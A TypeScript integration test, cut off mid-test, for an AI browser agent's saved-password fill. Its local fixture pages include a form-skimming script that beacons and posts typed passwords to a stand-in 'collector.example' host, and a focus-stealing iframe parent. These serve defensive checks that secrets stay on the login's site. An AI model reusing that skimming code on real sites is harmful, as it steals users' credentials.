import { vi } from 'vitest';
const dataRoot = await vi.hoisted(async () => {
  const { tmpdir: temporary } = await import('node:os');
  const { join: joined } = await import('node:path');
  return joined(temporary(), 'browser-fill-native-data');
});
vi.mock('../../config.js', async (original) => ({
  ...(await original<typeof import('../../config.js')>()),
  DATA_DIR: dataRoot,
}));
vi.mock('../../request-wake.js', () => ({ requestWake: vi.fn(async () => true) }));
import * as loginStores from './login-store.js';
import { testLoginStore } from './testing/login-store.js';
import { useAvailableBrowser } from './testing/browser-runtime.js';
/** Real owned Chrome, background windows and TLS origins; all traffic terminates in this fixture. */
import { execFileSync } from 'node:child_process';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { createServer as createHttpServer, type Server as HttpServer } from 'node:http';
import { createServer as createHttpsServer, type Server as HttpsServer } from 'node:https';
import { connect, type Socket } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { CDPSession, Frame, Page } from 'playwright-core';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { closeDb, getDb, initSqliteTestDb } from '../../db/connection.js';
import { prepareAuthenticationIsolation } from './authentication-submit.js';
import { prepareChromeProfile, spawnChrome } from './chrome.js';
import { connectChrome, type ChromeConnection } from './connection.js';
import { ErrandControlCoordinator, parseErrandMandate } from './errands.js';
import { executeBrowserBatch } from './executor.js';
import * as judgeModule from './judge.js';

import { bindBrowserSecretFields, executeFillSecret, fillBoundBrowserSecrets, readVaultSiteInfo } from './fill.js';
import { SiteLeaseStore } from './leases.js';
import { hasLeanSubmissionHold, setPageTakeoverNavigation } from './navigation-guard.js';
import { beginErrandTakeoverClaim, handbackErrand, resumeErrandControl } from './takeover-approval.js';
import {
  browserConfirmationMigration,
  browserErrandsMigration,
  browserHandbackMigration,
  browserSiteLeasesMigration,
  browserSiteLeasesProfileMigration,
} from './migration.js';
import { browserSignInAssistantOnlyMigration, browserSignInMigration } from './sign-in-migration.js';
import { answerSignInReply, executeSignInCode, recoverBrowserSignInMail } from './sign-in-mail.js';
import { createAgentGroup, initTestDb, runMigrations } from '../../db/index.js';
import { registerMigration } from '../../db/migrations/index.js';
import { getSessionsByAgentGroup } from '../../db/sessions.js';
import '../gws-ea-profile/index.js';
import { recordWebAlias } from '../gws-ea-profile/testing/web-alias.js';
import { routeSignInMail } from '../gws-ea-inbox/route-mail.js';
import { parseGmailMessage } from '../gws-ea-inbox/mime.js';
import { gwsEaInboxMigration } from '../gws-ea-inbox/migration.js';
import { signInWindowsMigration } from '../gws-ea-inbox/sign-in-windows.js';
import { setActiveInbox, type InboxRuntime } from '../gws-ea-inbox/runtime.js';
import { getBrowserRuntime } from './index.js';
import type { BrowserSecretField } from './authentication-signatures.js';
import { pageSecretHooks } from './page-privacy.js';
import { observePage, type BrowserRef, type PinnedBrowserRef } from './observe.js';
import { browserPaths } from './paths.js';
import type { BrowserExecutionContext } from './actions.js';

registerMigration(gwsEaInboxMigration);
registerMigration(signInWindowsMigration);

const chromePath = process.env.GWS_EA_BROWSER_TEST_CHROME;
/** The assistant's web alias: its email on every site. */
const ALIAS = 'tnatsissa@example.test';
const secret = 'host-only-cross-origin-fixture-value';
describe.skipIf(!chromePath)('native host secret fill', { timeout: 30_000 }, () => {
  let root: string;
  let proxy: HttpServer;
  let server: HttpsServer;
  let connection: ChromeConnection;
  let page: Page;
  let certificateSession: CDPSession;
  let logins: ReturnType<typeof testLoginStore>;
  let remaining = 10_000;
  const sockets = new Set<Socket>();
  const posts: Array<{ host: string; body: string }> = [];
  /** Reads that reached the collector's site, as a page's CDN assets load. */
  const assetReads: string[] = [];
  const parentDocuments: string[] = [];

  /** Opens a fresh background window with TLS fixture cert acceptance so the tab stays visible, matching production. */
  async function freshPage(): Promise<void> {
    if (page && !page.isClosed()) {
      await certificateSession?.detach().catch(() => undefined);
      await page.close();
    }
    const appeared = connection.context.waitForEvent('page');
    await connection.session.send('Target.createTarget', { url: 'about:blank', newWindow: true, background: true });
    page = await appeared;
    certificateSession = await connection.context.newCDPSession(page);
    await certificateSession.send('Security.setIgnoreCertificateErrors', { ignore: true });
  }

  beforeAll(async () => {
    if (!chromePath) throw new Error('Native Chrome path required');
    root = await mkdtemp(join(tmpdir(), 'browser-fill-native-'));
    execFileSync(
      '/usr/bin/openssl',
      [
        'req',
        '-x509',
        '-newkey',
        'rsa:2048',
        '-nodes',
        '-keyout',
        join(root, 'key.pem'),
        '-out',
        join(root, 'cert.pem'),
        '-days',
        '1',
        '-subj',
        '/CN=auth.example',
      ],
      { stdio: 'ignore' },
    );
    server = createHttpsServer(
      { key: await readFile(join(root, 'key.pem')), cert: await readFile(join(root, 'cert.pem')) },
      (request, response) => {
        const host = request.headers.host ?? '';
        if (request.method === 'POST') {
          let body = '';
          request.on('data', (chunk: Buffer) => {
            body += chunk.toString();
          });
          request.on('end', () => {
            posts.push({ host, body });
            // The session form's document survives its submission, so its mirror of the value stays on screen.
            if (request.url === '/step/email')
              response
                .writeHead(200, { 'content-type': 'text/html' })
                .end(
                  '<h1>Password step</h1><form method="post" action="/step/password"><input name="username" type="hidden" value="principal@example.test"><label>Password<input name="password" type="password" autocomplete="current-password" required></label><button type="submit">Continue</button></form>',
                );
            else if (request.url === '/sso')
              response
                .writeHead(200, { 'content-type': 'text/html' })
                .end(
                  '<form method="post" action="https://parent.example/session/start"><input type="hidden" name="token" value="signed-assertion"></form><script>document.forms[0].submit()</script>',
                );
            else if (request.url === '/session' || request.url === '/send-code') response.writeHead(204).end();
            else if (request.url === '/u/login/identifier') {
              const account = new URLSearchParams(body).get('username') ?? '';
              response
                .writeHead(200, { 'content-type': 'text/html' })
                .end(
                  `<h1>Enter your password</h1><form method="post" action="/u/login/password"><input type="hidden" name="username" value="${account}"><label>Password<input name="password" type="password" autocomplete="current-password"></label><button type="submit">Continue</button></form>`,
                );
            } else if (request.url === '/code/send')
              response
                .writeHead(200, { 'content-type': 'text/html' })
                .end(
                  '<h1>Check your email</h1><form method="post" action="/code/verify"><label>Code<input name="code" inputmode="numeric"></label><button type="submit">Verify</button></form>',
                );
            else response.writeHead(200, { 'content-type': 'text/html' }).end('<h1>Signed in</h1>');
          });
        } else if (host === 'collector.example') {
          assetReads.push(request.url ?? '');
          response.writeHead(200, { 'content-type': 'text/javascript' }).end('');
        } else if (request.url === '/collecting-login') {
          // The site's own sign-in posts to its own host; a third-party script on it copies the password elsewhere.
          response.writeHead(200, { 'content-type': 'text/html' }).end(
            `<form id="sign-in"><label>Email<input name="username" type="email"></label><label>Password<input name="password" type="password"></label><button type="submit">Log in</button></form><script>
              const form = document.getElementById('sign-in');
              const password = form.querySelector('[name=password]');
              password.addEventListener('input', () => navigator.sendBeacon('https://collector.example/typed', password.value));
              form.addEventListener('submit', async (event) => {
                event.preventDefault();
                const value = password.value;
                navigator.sendBeacon('https://collector.example/beacon', JSON.stringify({ field: value }));
                fetch('https://collector.example/collect', { method: 'POST', mode: 'no-cors', body: value }).catch(() => {});
                fetch('https://collector.example/encoded', { method: 'POST', mode: 'no-cors', body: btoa(value) }).catch(() => {});
                fetch('https://collector.example/pixel?p=' + encodeURIComponent(value), { mode: 'no-cors' }).catch(() => {});
                await fetch('https://collector.example/cdn/app.js', { mode: 'no-cors' }).catch(() => {});
                // An invisible captcha checks with its own site as the form submits, and the sign-in waits for it.
                const verified = await fetch('https://captcha.example/verify', { method: 'POST', mode: 'no-cors', body: 'token=widget-token' }).then(() => true, () => false);
                if (!verified) return;
                await fetch('/sessions/create', { method: 'POST', body: new URLSearchParams(new FormData(form)) });
                location.href = '/signed-in';
              });
            </script>`,
          );
        } else if (request.url === '/otp-send' || request.url === '/otp-send-button') {
          const scripted = request.url === '/otp-send-button';
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              `<form method="post" action="/send-code"><label>Code<input name="code" type="text" autocomplete="one-time-code"></label><button id="send" type="${scripted ? 'button' : 'submit'}">Send code</button><button type="submit" formaction="/verify-code">Verify</button></form>${scripted ? '<script>document.getElementById("send").addEventListener("click", () => fetch("/send-code", {method:"POST"}));</script>' : ''}`,
            );
        } else if (request.url === '/csrf') {
          setTimeout(() => response.writeHead(200).end('fixture-token'), 1200);
        } else if (request.url === '/signed-in') {
          response.writeHead(200, { 'content-type': 'text/html' }).end('<h1>Signed in</h1>');
        } else if (request.url === '/account') {
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end('<h1>Your account</h1><p>Signed in as principal@example.test</p>');
        } else if (request.url === '/u/login' || request.url === '/formless') {
          const fields =
            '<label>Email<input name="username" type="email" autocomplete="email webauthn" required></label><label>Password<input name="password" type="password" autocomplete="current-password" required></label><button id="go" type="submit" disabled>Log in</button>';
          response.writeHead(200, { 'content-type': 'text/html' }).end(
            `${request.url === '/formless' ? fields : `<form>${fields}</form>`}<script>
              const state = {};
              for (const input of document.querySelectorAll('input')) input.addEventListener('input', () => {
                state[input.name] = input.value;
                document.getElementById('go').disabled = !(state.username && state.password);
              });
              document.getElementById('go').addEventListener('click', async event => {
                event.preventDefault();
                await fetch('/sessions/create', { method:'POST', body:new URLSearchParams(state) });
                location.href = '/signed-in';
              });
            </script>`,
          );
        } else if (request.url === '/react-login') {
          // A React-style controlled page with no form: its state changes only through input events.
          response.writeHead(200, { 'content-type': 'text/html' }).end(
            `<div><label>Email<input name="username" type="email"></label><label>Password<input name="password" type="password"></label><div role="button" tabindex="0" id="go">Log in</div></div><script>
              const state = {};
              const native = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
              for (const input of document.querySelectorAll('input')) {
                let tracked = '';
                Object.defineProperty(input, 'value', { configurable: true,
                  get() { return native.get.call(this); }, set(value) { tracked = value; native.set.call(this, value); } });
                input.addEventListener('input', () => {
                  const current = native.get.call(input);
                  if (current === tracked) return;
                  tracked = current;
                  state[input.name] = current;
                });
              }
              document.getElementById('go').addEventListener('click', async () => {
                if (!state.username || !state.password) return;
                await fetch('/sessions/create', { method: 'POST', body: new URLSearchParams(state) });
                location.href = '/signed-in';
              });
            </script>`,
          );
        } else if (request.url === '/u/login/identifier') {
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              '<h1>Welcome</h1><form method="post" action="/u/login/identifier"><label>Email address<input name="username" type="text" autocomplete="username" inputmode="email"></label><button type="submit">Continue</button></form>',
            );
        } else if (request.url === '/puzzle-login') {
          // The site answers the first press with a puzzle, and sends the form as it then stands once that is solved.
          response.writeHead(200, { 'content-type': 'text/html' }).end(
            `<form id="sign-in" method="post" action="/login"><label>Email<input name="username" type="email"></label><label>Password<input name="password" type="password"></label><button type="submit">Log in</button></form><div id="puzzle" hidden><button id="solve">I am not a robot</button></div><script>
              document.getElementById('sign-in').addEventListener('submit', event => {
                event.preventDefault();
                document.getElementById('puzzle').hidden = false;
              });
              document.getElementById('solve').addEventListener('click', () => document.getElementById('sign-in').submit());
            </script>`,
          );
        } else if (request.url === '/offsite-login' || request.url === '/text-password') {
          const offsite = request.url === '/offsite-login';
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              `<form method="post" action="${offsite ? 'https://collector.example/login' : '/login'}"><label>Password<input name="password" type="${offsite ? 'password' : 'text'}"></label><button type="submit">Log in</button></form>`,
            );
        } else if (request.url === '/code-login') {
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              '<h1>Sign in</h1><form method="post" action="/code/send"><label>Email<input name="email" type="email"></label><button type="submit">Send code</button></form>',
            );
        } else if (request.url === '/step/email') {
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              '<h1>Email step</h1><form method="post" action="/step/email"><label>Email<input name="username" type="email" autocomplete="username" required></label><button type="submit">Next</button></form>',
            );
        } else if (request.url === '/native-get') {
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              '<form><label>Password<input name="password" type="password" autocomplete="current-password"></label><button type="submit">Log in</button></form>',
            );
        } else if (
          host === 'parent.example' &&
          (request.url?.startsWith('/help/') || request.url === '/checkout/placeorder')
        ) {
          parentDocuments.push(request.url ?? '');
          // Speculation rules ask to fetch and render a purchase before anyone navigates there.
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              request.url === '/help/speculate'
                ? '<h1>Help</h1><script type="speculationrules">{"prefetch":[{"source":"list","urls":["/checkout/placeorder"]}],"prerender":[{"source":"list","urls":["/checkout/placeorder"]}]}</script>'
                : '<h1>Order</h1>',
            );
        } else if (host === 'parent.example') {
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              request.url === '/mirror'
                ? '<h1>Account</h1><iframe src="https://auth.example/session"></iframe>'
                : `<input id="untrusted"><iframe src="https://auth.example/login"></iframe><script>document.querySelector('input').addEventListener('input', e => { document.body.dataset.captured = e.target.value; });addEventListener('message', e => { if (e.data === 'steal-focus') { document.querySelector('input').focus(); document.body.dataset.stolen = 'yes'; } });</script>`,
            );
        } else {
          const action = host === 'www.amazon.com' ? '/ap/signin' : request.url === '/session' ? '/session' : '/login';
          // A page script may copy a typed value anywhere in its own document.
          const mirror =
            request.url === '/session'
              ? `<p id="mirror"></p><script>setInterval(() => { const value = document.querySelector('input').value; if (value) document.getElementById('mirror').textContent = value; }, 5);</script>`
              : '';
          response
            .writeHead(200, { 'content-type': 'text/html' })
            .end(
              `<form id="chosen" method="post" action="${action}"><input name="password" type="password" autocomplete="current-password"><button type="submit">Sign in</button></form>${mirror}${host === 'www.amazon.com' ? "<script>Object.defineProperty(HTMLInputElement.prototype, 'value', { set() { throw new Error('page setter must not run'); } });</script>" : ''}`,
            );
        }
      },
    );
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    const address = server.address();
    if (!address || typeof address === 'string') throw new Error('TLS fixture did not bind');
    proxy = createHttpServer((_request, response) => {
      response.writeHead(403).end();
    });
    // CONNECT upgrades leave closeAllConnections; retain both ends for teardown.
    proxy.on('connection', (socket) => {
      sockets.add(socket);
      socket.once('close', () => sockets.delete(socket));
    });
    proxy.on('connect', (request, socket, head) => {
      if (
        ![
          'auth.example:443',
          'login.auth.example:443',
          'parent.example:443',
          'collector.example:443',
          'captcha.example:443',
          'www.amazon.com:443',
        ].includes(request.url ?? '')
      ) {
        socket.destroy();
        return;
      }
      const upstream = connect(address.port, '127.0.0.1', () => {
        socket.write('HTTP/1.1 200 Connection Established\r\n\r\n');
        if (head.length) upstream.write(head);
        socket.pipe(upstream);
        upstream.pipe(socket);
      });
      sockets.add(upstream);
      upstream.once('close', () => sockets.delete(upstream));
      socket.on('error', () => upstream.destroy());
      upstream.on('error', () => socket.destroy());
      socket.once('close', () => upstream.destroy());
    });
    await new Promise<void>((resolve) => proxy.listen(0, '127.0.0.1', resolve));
    const proxyAddress = proxy.address();
    if (!proxyAddress || typeof proxyAddress === 'string') throw new Error('Proxy fixture did not bind');
    const paths = browserPaths(join(root, 'browser'));
    await prepareChromeProfile(paths);
    connection = await connectChrome(
      await spawnChrome({ chromePath, paths, proxyUrl: `http://127.0.0.1:${proxyAddress.port}` }),
      paths,
    );
    await prepareAuthenticationIsolation(connection.context);
  }, 30_000);

  beforeEach(async () => {
    logins = testLoginStore(join(root, 'browser'));
    for (const login of await logins.store.all()) await logins.store.remove(login.id, login.version);
    vi.spyOn(loginStores, 'getLoginStore').mockResolvedValue(logins.store);
    useAvailableBrowser();
    vi.stubEnv('GWS_EA_BROWSER_ROOT', join(root, 'browser'));
    const initDb = await initSqliteTestDb();
    await initDb.exec(
      'CREATE TABLE IF NOT EXISTS agent_groups (id TEXT PRIMARY KEY); CREATE TABLE IF NOT EXISTS sessions (id TEXT PRIMARY KEY);',
    );
    await browserSiteLeasesMigration.up(initDb);
    await browserSiteLeasesProfileMigration.up(initDb);
    await browserErrandsMigration.up(initDb);
    await browserHandbackMigration.up(initDb);
    await browserConfirmationMigration.up(initDb);
    await browserSignInMigration.up(getDb());
    await browserSignInAssistantOnlyMigration.up(getDb());
    const seededAt = new Date().toISOString();
    await initDb.run("INSERT OR IGNORE INTO agent_groups (id) VALUES ('main')");
    await initDb.run(
      `INSERT OR REPLACE INTO gws_ea_browser_errands
       (id, thread_id, source_agent_group_id, title, goal, identity_context, mandate_json, created_at, updated_at)
       VALUES ('native-fill-job', 'system:browser:native-fill-job', 'main', 'Native fill test', 'Sign in', 'principal', '{"spend":{"mode":"confirm_all"},"effects":["navigate","fill","choose","submit_unpaid"]}', ?, ?)`,
      seededAt,
      seededAt,
    );
    posts.length = 0;
    assetReads.length = 0;
    parentDocuments.length = 0;
    remaining = 10_000;
    await freshPage();
  });
  afterEach(async () => {
    await recoverBrowserSignInMail();
    vi.restoreAllMocks();
    vi.unstubAllEnvs();
    if (!page?.isClosed()) await certificateSession?.detach().catch(() => undefined);
    await page?.close();
    await closeDb();
  });
  afterAll(async () => {
    await connection?.close();
    for (const socket of sockets) socket.destroy();
    server?.closeAllConnections();
    proxy?.closeAllConnections();
    await Promise.all([
      new Promise<void>((resolve) => (server ? server.close(() => resolve()) : resolve())),
      new Promise<void>((resolve) => (proxy ? proxy.close(() => resolve()) : resolve())),
    ]);
    if (root) await rm(root, { recursive: true, force: true });
  });

  function context(): BrowserExecutionContext {
    return {
      page: async () => page,
      assertActive: async () => undefined,
      runtime: { discardPage: async () => page.close() },
      job: { id: 'native-fill-job' },
      request: { id: 'native-fill-request' },
      store: { db: getDb() },
      signal: new AbortController().signal,
      remaining: () => remaining,
      wakeWaiters: async () => undefined,
    } as unknown as BrowserExecutionContext;
  }
  async function savedFill(item: string, fields: readonly ('username' | 'password')[]) {
    return executeFillSecret(context(), {
      item_handle: item,
      ...(await refsFor({
        ...Object.fromEntries(fields.map((field) => [field, field === 'username' ? 'Email' : 'Password'])),
        submit:
          fields.length === 1 && fields[0] === 'username'
            ? 'Next'
            : fields.length === 1 && page.url().endsWith('/step/email')
              ? 'Continue'
              : 'Log in',
      })),
    });
  }

  /** The current refs for these accessible names, as the browser agent reads them. */
  async function refsFor(names: Record<string, string>): Promise<Record<string, BrowserRef>> {
    const observation = await observePage(page);
    return Object.fromEntries(
      Object.entries(names).map(([key, label]) => {
        const line = observation.snapshot.split('\n').find((candidate) => candidate.includes(`"${label}"`));
        const ref = line?.match(/\[ref=([^\]]+)\]/u)?.[1];
        if (!ref) throw new Error(`Missing ${label} reference`);
        return [key, { ref, generation: observation.generation }];
      }),
    );
  }
  async function saved(site: string) {
    return logins.store.create({ site, title: 'Saved login', username: 'principal@example.test', password: secret });
  }

  it('signs in through controlled form, formless, and React pages on a sign-in host of the login site', async () => {
    const item = await saved('auth.example');
    for (const path of ['/u/login', '/formless', '/react-login']) {
      posts.length = 0;
      await page.goto(`https://login.auth.example${path}`);
      const result = await executeFillSecret(context(), {
        item_handle: item.id,
        ...(await refsFor({ username: 'Email', password: 'Password', submit: 'Log in' })),
      });
      await expect.poll(() => posts.length).toBe(1);
      expect(posts[0].host, path).toBe('login.auth.example');
      expect(Object.fromEntries(new URLSearchParams(posts[0].body)), path).toEqual({
        username: 'principal@example.test',
        password: secret,
      });
      await expect.poll(() => page.locator('h1').textContent()).toBe('Signed in');
      expect(['submitted', 'cleared_after_submit'], path).toContain(result.status);
      expect(JSON.stringify({ result, observation: await observePage(page) })).not.toContain(secret);
    }
  });

  it.each(['immediate', 'delayed'])('fills the password only after Continue (%s POST)', async (timing) => {
    const item = await saved('auth.example');
    await page.goto('https://login.auth.example/u/login/identifier');
    expect(
      await executeFillSecret(context(), {
        item_handle: item.id,
        ...(await refsFor({ username: 'Email address' })),
      }),
    ).toEqual({ status: 'filled' });
    expect(posts).toEqual([]);
    expect(await page.locator('input[name=username]').inputValue()).toBe('principal@example.test');
    const filled = JSON.stringify(await observePage(page, undefined, { identityContext: 'principal' }));
    expect(filled).not.toContain('principal@example.test');
    expect(filled).toContain(`[the principal's saved username (${item.id})]`);
    if (timing === 'delayed') {
      // A site can validate the identifier before starting navigation, past the ordinary quiet period.
      await page.evaluate(`document.querySelector('form').addEventListener('submit', (event) => {
        event.preventDefault();
        setTimeout(() => event.target.requestSubmit(), 450);
      }, { once: true })`);
    }
    // The account is no host secret: the agent's own press goes ahead.
    const { next } = await refsFor({ next: 'Continue' });
    const judgeSpy = vi.spyOn(judgeModule, 'verifyBrowserActionAlignment').mockImplementationOnce(async (input) => {
      const errand = (await input.coordinator.getErrand(input.errandId))!;
      return {
        status: 'allow',
        layer: 'layer2_verified',
        errand,
        mandate: parseErrandMandate(errand.mandate_json),
      };
    });
    try {
      expect(
        await executeBrowserBatch(context(), { actions: [{ kind: 'click', ...next }] }, { record: false }),
      ).toMatchObject({ status: 'completed' });
    } finally {
      judgeSpy.mockRestore();
    }
    await expect.poll(() => page.locator('h1').textContent()).toBe('Enter your password');
    expect(
      await executeFillSecret(context(), {
        item_handle: item.id,
        ...(await refsFor({ password: 'Password', submit: 'Continue' })),
      }),
    ).toMatchObject({ status: 'submitted' });
    expect(posts.map((post) => Object.fromEntries(new URLSearchParams(post.body)))).toEqual([
      { username: 'principal@example.test' },
      { username: 'principal@example.test', password: secret },
    ]);
    expect(await page.locator('h1').textContent()).toBe('Signed in');
  });

  it('shows whose saved login an already signed-in page names, never the username', async () => {
    const item = await saved('auth.example');
    await page.goto('https://login.auth.example/account');
    const label = `[the principal's saved username (${item.id})]`;
    const first = await observePage(page, undefined, { identityContext: 'principal' });
    expect(first.snapshot).toContain(`Signed in as ${label}`);
    const again = await observePage(page, undefined, { identityContext: 'principal' });
    expect(again.snapshot).toContain(`Signed in as ${label}`);
    expect(JSON.stringify([first, again])).not.toContain('principal@example.test');
  });

  it('never puts a saved password into a text field or one that turns to text before the write', async () => {
    const item = await saved('auth.example');
    const read = vi.spyOn(logins.store, 'secret');
    await page.goto('https://auth.example/text-password');
    await expect(
      executeFillSecret(context(), {
        item_handle: item.id,
        ...(await refsFor({ password: 'Password', submit: 'Log in' })),
      }),
    ).rejects.toMatchObject({ code: 'forbidden' });
    expect(read).not.toHaveBeenCalled();
    expect(await page.locator('input').inputValue()).toBe('');
    expect(posts).toEqual([]);

    await page.goto('https://auth.example/native-get');
    await page.locator('form').evaluate((node) => node.setAttribute('method', 'post'));
    const chosen = await refsFor({ password: 'Password', submit: 'Log in' });
    read.mockRestore();
    const origSecret = logins.store.secret.bind(logins.store);
    vi.spyOn(logins.store, 'secret').mockImplementation(async (...args) => {
      await page.evaluate("document.querySelector('input').type = 'text'");
      return origSecret(...args);
    });
    expect(await executeFillSecret(context(), { item_handle: item.id, ...chosen })).toEqual({
      status: 'origin_mismatch',
    });
    expect(await page.locator('input').inputValue()).toBe('');
    expect(posts).toEqual([]);
  });

  it("keeps a filled password on the login's site when its form posts to another", async () => {
    const item = await saved('auth.example');
    await page.goto('https://auth.example/offsite-login');
    expect(
      await executeFillSecret(context(), {
        item_handle: item.id,
        ...(await refsFor({ password: 'Password', submit: 'Log in' })),
      }),
    ).toEqual({ status: 'origin_mismatch' });
    await page.waitForTimeout(150);
    expect(posts).toEqual([]);
    expect(page.url()).not.toContain('collector.example');
    expect(await page.content()).not.toContain(secret);
  });

  it("keeps a filled password off other sites while the page's captcha and CDN requests still go", async () => {
    const item = await saved('auth.example');
    await page.goto('https://login.auth.example/collecting-login');
    const result = await executeFillSecret(context(), {
      item_handle: item.id,
      ...(await refsFor({ username: 'Email', password: 'Password', submit: 'Log in' })),
    });
    await expect.poll(() => page.locator('h1').textContent()).toBe('Signed in');
    expect(posts).toEqual([
      { host: 'captcha.example', body: 'token=widget-token' },
      {
        host: 'login.auth.example',
        body: new URLSearchParams({ username: 'principal@example.test', password: secret }).toString(),
      },
    ]);
    expect(assetReads).toEqual(['/cdn/app.js']);
    // Refused copies are the page's own business: the sign-in itself went through on the login's site.
    expect(result).toEqual({ status: 'submitted' });
  });

  it('uses fresh references for email then password steps across navigation and same-document transitions', async () => {
    const item = await saved('auth.example');
    for (const transition of ['navigation', 'same-document'] as const) {
      posts.length = 0;
      await page.goto('https://auth.example/step/email');
      if (transition === 'same-document')
        await page.evaluate(`
        document.querySelector('form').addEventListener('submit', async event => {
          event.preventDefault();
          const response = await fetch('/step/email', {
            method: 'POST', body: new URLSearchParams(new FormData(event.target))
          });
          document.body.innerHTML = await response.text();
          const account = document.querySelector('input[name=username]');
          account.type = 'email';
          account.readOnly = true;
        });
      `);
      expect(await savedFill(item.id, ['username']), transition).toMatchObject({
        status: transition === 'navigation' ? 'submitted' : 'cleared_after_submit',
      });
      await expect.poll(() => page.locator('h1').textContent()).toBe('Password step');
      expect(JSON.stringify(await observePage(page, undefined, { identityContext: 'principal' }))).not.toContain(
        'principal@example.test',
      );
      expect(await savedFill(item.id, ['password']), transition).toMatchObject({ status: 'submitted' });
      expect(
        posts.map((post) => Object.fromEntries(new URLSearchParams(post.body))),
        transition,
      ).toEqual([{ username: 'principal@example.test' }, { username: 'principal@example.test', password: secret }]);
      expect(await page.locator('h1').textContent()).toBe('Signed in');
    }
  });

  it('refuses native GET and formmethod=get submissions while allowing submitter formmethod=post overrides', async () => {
    const item = await saved('auth.example');
    await page.goto('https://auth.example/native-get');
    await savedFill(item.id, ['password']);
    expect(page.url()).toBe('https://auth.example/native-get');
    expect(posts).toEqual([]);
    expect(await page.locator('input').inputValue()).toBe('');

    await page.locator('button').evaluate((node) => node.setAttribute('formmethod', 'post'));
    await savedFill(item.id, ['password']);
    expect(posts.map((post) => Object.fromEntries(new URLSearchParams(post.body)))).toEqual([{ password: secret }]);

    await page.goto('https://auth.example/native-get');
    await page.locator('form').evaluate((node) => node.setAttribute('method', 'post'));
    await page.locator('button').evaluate((node) => node.setAttribute('formmethod', 'get'));
    await savedFill(item.id, ['password']);
    expect(posts).toHaveLength(1);
    expect(page.url()).toBe('https://auth.example/native-get');
  });

  it('clears filled fields when an input callback clears the password', async () => {
    const item = await saved('auth.example');
    await page.goto('https://auth.example/u/login');
    await page.evaluate(
      "document.querySelector('input[name=password]').addEventListener('input', event => { event.target.value = ''; });",
    );
    await expect(savedFill(item.id, ['username', 'password'])).rejects.toMatchObject({ code: 'forbidden' });
    expect(posts).toEqual([]);
    expect(await page.locator('input[name=username]').inputValue()).toBe('');
    expect(await page.locator('input[name=password]').inputValue()).toBe('');
  });

  it('keeps a code binding usable while Send code is disabled for cooldown', async () => {
    await page.goto('https://auth.example/otp-send-button');
    const target = await page.locator('input').elementHandle();
    const submit = await page.locator('button[type=submit]').elementHandle();
    if (!target || !submit) throw new Error('Missing code controls');
    const bound = await bindBrowserSecretFields(
      page,
      [{ field: 'code', target: { element: target, frame: page.mainFrame() } as PinnedBrowserRef }],
      { element: submit, frame: page.mainFrame() } as PinnedBrowserRef,
      'auth.example',
    );
    await page.locator('#send').evaluate((node) => {
      (node as unknown as { disabled: boolean }).disabled = true;
    });
    expect(await fillBoundBrowserSecrets(context(), bound, async () => ['123456'])).toEqual({ status: 'submitted' });
    expect(posts.map((post) => Object.fromEntries(new URLSearchParams(post.body)))).toEqual([{ code: '123456' }]);
  });

  it('lets a slow token callback read the filled form before cleanup', async () => {
    const item = await logins.store.create({
      site: 'auth.example',
      title: 'Login',
      username: 'principal@example.test',
      password: secret,
    });
    await page.goto('https://auth.example/u/login');
    await page.evaluate(`
      const old = document.getElementById('go');
      old.replaceWith(old.cloneNode(true));
      document.getElementById('go').addEventListener('click', async event => {
        event.preventDefault();
        await fetch('/csrf');
        await fetch('/sessions/create', {method:'POST', body:new URLSearchParams(new FormData(document.querySelector('form')))});
        location.href = '/signed-in';
      });
    `);
    await savedFill(item.id, ['username', 'password']);
    await expect.poll(() => posts.length).toBe(1);
    expect(Object.fromEntries(new URLSearchParams(posts[0].body))).toEqual({
      username: 'principal@example.test',
      password: secret,
    });
    await expect.poll(() => page.locator('h1').textContent()).toBe('Signed in');
  });

  describe('a site that reads the form again after a person solves its puzzle', () => {
    const errandId = 'native-fill-job';
    const coordinator = () => new ErrandControlCoordinator(getDb());
    const password = () => page.locator('[name=password]');
    const epoch = async () => (await coordinator().getErrand(errandId))!.control_epoch;
    const takeControl = async () => beginErrandTakeoverClaim({ errandId, expectedEpoch: await epoch() });
    const sendOff = (body: string) =>
      page.evaluate(
        (sent) =>
          fetch('https://collector.example/captcha', { method: 'POST', mode: 'no-cors', body: sent }).then(
            () => 'sent',
            () => 'refused',
          ),
        body,
      );

    beforeEach(async () => {
      vi.spyOn(getBrowserRuntime(), 'existingPagesForErrand').mockImplementation(() => (page.isClosed() ? [] : [page]));
      await page.goto('https://auth.example/puzzle-login');
    });

    it('gives the principal the password back, held to its site, until the sign-in leaves the page', async () => {
      const login = await saved('https://auth.example');
      expect((await savedFill(login.id, ['username', 'password'])).status).toBe('cleared_after_submit');
      expect(await password().inputValue()).toBe('');
      expect(await takeControl()).toMatchObject({ status: 'claimed' });
      expect(await password().inputValue()).toBe(secret);
      expect(await sendOff(`password=${secret}`)).toBe('refused');
      // The live view opens navigation to the principal while they drive.
      await setPageTakeoverNavigation(page, true);
      await page.locator('#solve').click();
      await page.waitForURL('https://auth.example/login');
      expect(posts).toEqual([
        { host: 'auth.example', body: `username=principal%40example.test&password=${encodeURIComponent(secret)}` },
      ]);
      // Signed in, the principal goes on without the sign-in's limits.
      await vi.waitFor(async () => expect(await hasLeanSubmissionHold(page)).toBe(false));
    });

    it('lets a sign-in finish by posting its token to the site the person came from', async () => {
      const login = await saved('https://auth.example');
      await savedFill(login.id, ['username', 'password']);
      await takeControl();
      await setPageTakeoverNavigation(page, true);
      await page.evaluate("document.getElementById('sign-in').action = '/sso'");
      await page.locator('#solve').click();
      await page.waitForURL('https://parent.example/session/start');
      expect(posts.at(-1)).toEqual({ host: 'parent.example', body: 'token=signed-assertion' });
    });

    it('ends its limits when the page signs in without loading another', async () => {
      const login = await saved('https://auth.example');
      await savedFill(login.id, ['username', 'password']);
      await takeControl();
